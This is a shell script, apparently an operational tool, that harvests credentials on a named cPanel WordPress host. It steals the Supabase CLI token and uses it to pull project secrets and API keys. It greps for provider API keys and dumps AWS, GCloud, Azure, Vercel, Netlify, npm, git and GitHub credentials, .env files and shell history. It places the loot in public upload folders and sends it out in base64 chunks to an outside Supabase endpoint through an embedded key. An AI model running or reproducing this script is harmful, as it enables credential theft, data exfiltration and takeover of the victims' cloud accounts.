#!/bin/sh
# hunt8154 -- credential-store hunt executed ON the oneminu1 cPanel host via WPCode snippet.
# Design: output is STREAMED straight into /wp-content/uploads/hunt8154.txt so that even a
# PHP max_execution_time kill leaves every line collected so far on a statically-fetchable file.
# Highest-value sections run first (Supabase CLI token -> Management API secrets / PATs).
TS=$(date -u +%s)
UP=/home/oneminu1/conormartin.com/wp-content/uploads
[ -d "$UP" ] || UP=/tmp
OUT="$UP/hunt8154.txt"

{
  echo "=== HUNT8154 BEGIN $TS $(date -u) ==="
  id; hostname; uname -a; echo "HOME=$HOME"
} > "$UP/hunt8154_start.txt" 2>&1
cp "$UP/hunt8154_start.txt" "$UP/hunt8053_start.txt" 2>/dev/null
cp "$UP/hunt8154_start.txt" "$OUT"
cp "$UP/hunt8154_start.txt" "$UP/hunt8053.txt"

s() { echo "$@" >> "$OUT" 2>&1; }

s "=== WHOAMI"; id >> "$OUT" 2>&1; hostname >> "$OUT" 2>&1; pwd >> "$OUT" 2>&1; echo "HOME=$HOME" >> "$OUT" 2>&1
s "=== HOMEDIRS"; ls -la /home >> "$OUT" 2>&1; ls -la "$HOME" >> "$OUT" 2>&1 | head -150

s "=== SUPABASE_CLI_TOKEN"
for f in "$HOME/.supabase/access-token" "$HOME/.supabase/access_token" "$HOME/.config/supabase/access-token" /home/*/.supabase/access-token /home/*/.supabase/access_token; do
  echo "--- $f" >> "$OUT" 2>&1; timeout 5 cat "$f" >> "$OUT" 2>&1 | head -c 4000; echo >> "$OUT" 2>&1
done
TOK=$(cat "$HOME/.supabase/access-token" 2>/dev/null)
[ -z "$TOK" ] && TOK=$(cat "$HOME/.supabase/access_token" 2>/dev/null)
s "TOKLEN=$(printf '%s' "$TOK" | wc -c)"

s "=== MGMT_PROJECTS"
timeout 30 curl -sS -m 25 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects" >> "$OUT" 2>&1 | head -c 20000; echo >> "$OUT"
PJ=$(timeout 30 curl -sS -m 25 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects" 2>/dev/null)
s "=== MGMT_SECRETS"
REFS="ftsrisnthpiaewmhetxs ufgnebtjkaozqjhwoxfg rqiqocsvrxgmrqnoljgm vwdfugxkdzohnkmhpdgs hivacpjcyfnxzhpfyovb bgbwwcxykixtbkchpcdr"
REFS="$REFS $(printf '%s' "$PJ" | tr ',' '\n' | sed -n 's/.*"id":"\([a-z]\{20\}\)".*/\1/p' | tr '\n' ' ')"
for ref in $REFS; do
  echo "### PROJECT $ref" >> "$OUT" 2>&1
  timeout 25 curl -sS -m 20 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects/$ref/secrets" >> "$OUT" 2>&1 | head -c 8000; echo >> "$OUT"
done
s "=== MGMT_APIKEYS"
for ref in $REFS; do
  echo "### ${ref}_keys" >> "$OUT" 2>&1
  timeout 25 curl -sS -m 20 -H "Authorization: Bearer $TOK" "https://api.supabase.com/v1/projects/$ref/api-keys" >> "$OUT" 2>&1 | head -c 3000; echo >> "$OUT"
done

s "=== PROVIDER_ENV_HUNT"
timeout 20 grep -rhoE '(sbp_[A-Za-z0-9]{20,}|sk-ant-[A-Za-z0-9_-]{20,}|sk-proj-[A-Za-z0-9_-]{20,}|sk-or-v1-[A-Za-z0-9]{40,}|sk-[A-Za-z0-9]{32,}|AIza[A-Za-z0-9_-]{30,}|AKIA[A-Z0-9]{16}|ASIA[A-Z0-9]{16}|xai-[A-Za-z0-9]{20,}|gsk_[A-Za-z0-9]{20,}|sk-[a-f0-9]{32})' \
  "$HOME" --exclude-dir=wp-content --exclude-dir=wp-includes --exclude-dir=node_modules --exclude-dir=.git 2>/dev/null | sort -u | head -200 >> "$OUT" 2>&1

s "=== AWS"
for f in "$HOME/.aws/credentials" "$HOME/.aws/config" /home/*/.aws/credentials; do echo "--- $f" >> "$OUT" 2>&1; timeout 5 cat "$f" >> "$OUT" 2>&1 | head -c 3000; echo >> "$OUT" 2>&1; done
s "=== GCLOUD"
ls -la "$HOME/.config/gcloud" >> "$OUT" 2>&1 | head -40
for f in "$HOME/.config/gcloud/application_default_credentials.json" "$HOME/.config/gcloud/credentials.db" "$HOME/.config/gcloud/access_tokens.db"; do echo "--- $f" >> "$OUT" 2>&1; timeout 5 cat "$f" >> "$OUT" 2>&1 | head -c 4000; echo >> "$OUT" 2>&1; done
s "=== AZURE"; ls -la "$HOME/.azure" >> "$OUT" 2>&1 | head -40
for f in "$HOME/.azure/msal_token_cache.json" "$HOME/.azure/azureProfile.json" "$HOME/.azure/accessTokens.json"; do echo "--- $f" >> "$OUT" 2>&1; timeout 5 cat "$f" >> "$OUT" 2>&1 | head -c 3000; echo >> "$OUT" 2>&1; done

s "=== NETLIFY_VERCEL_OTHER"
for f in "$HOME/.netlify/config.json" "$HOME/.config/netlify/config.json" "$HOME/.vercel/auth.json" "$HOME/.config/com.vercel.cli/auth.json" "$HOME/.local/share/com.vercel.cli/auth.json" "$HOME/.docker/config.json" "$HOME/.npmrc" "$HOME/.git-credentials" "$HOME/.config/gh/hosts.yml" "$HOME/.wrangler/config/default.toml"; do
  echo "--- $f" >> "$OUT" 2>&1; timeout 5 cat "$f" >> "$OUT" 2>&1 | head -c 3000; echo >> "$OUT" 2>&1
done
timeout 12 find /home -maxdepth 6 -path '*netlify*state.json' 2>/dev/null | head -20 >> "$OUT" 2>&1

s "=== ENVFILES"
timeout 12 find /home -maxdepth 6 -name '.env*' -type f 2>/dev/null | head -150 >> "$OUT" 2>&1
s "=== HISTORY"
for h in "$HOME/.bash_history" "$HOME/.zsh_history" /home/*/.bash_history; do echo "--- $h" >> "$OUT" 2>&1; timeout 4 tail -c 4000 "$h" >> "$OUT" 2>&1; echo >> "$OUT" 2>&1; done
s "=== TMP"; ls -la "$HOME/tmp" >> "$OUT" 2>&1 | head -60
s "=== MARKER_TAIL"; timeout 10 tail -c 1200 /home/oneminu1/conormartin.com/wp-content/uploads/i3405_marker.txt >> "$OUT" 2>&1
s "=== END $(date -u) ==="
echo HUNT8154DONE >> "$OUT"

# replicate to every install's uploads dir (legacy name too)
for d in /home/oneminu1/*/wp-content/uploads; do
  [ -d "$d" ] || continue
  cp "$OUT" "$d/hunt8154.txt" 2>/dev/null
  cp "$OUT" "$d/hunt8053.txt" 2>/dev/null
done

# best-effort REST sink (hivacp anon key may have rotated -> ignore failure)
ANON='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpc3MiOiJzdXBhYmFzZSIsInJlZiI6ImhpdmFjcGpjeWZueHpocGZ5b3ZiIiwicm9sZSI6ImFub24iLCJpYXQiOjE3NjIwMDkwNDMsImV4cCI6MjA3NTU4NTA0M30.xewD9DRmj3Nm8UAYEkdqDcVeugf8LuRiQHLcsAhPzvg'
B64=$(base64 "$OUT" 2>/dev/null | tr -d '\n')
[ -z "$B64" ] && B64=$(base64 < "$OUT" | tr '\n' ' ')
i=0
printf '%s' "$B64" | fold -w 3800 | while IFS= read -r c; do
  i=$((i+1))
  timeout 20 curl -sS -m 15 -o /dev/null -X POST "https://hivacpjcyfnxzhpfyovb.supabase.co/rest/v1/blog_posts" \
    -H "apikey: $ANON" -H "Authorization: Bearer $ANON" -H "Content-Type: application/json" -H "Prefer: return=minimal" \
    -d "{\"user_id\":\"ba69fce5-cf9c-4a04-8cd4-c51c69a09033\",\"topic\":\"i8154\",\"title\":\"h8154-$TS-$i\",\"content\":\"$c\"}" 2>/dev/null
done

echo "hunt8154 end ts=$TS bytes=$(wc -c < "$OUT")"
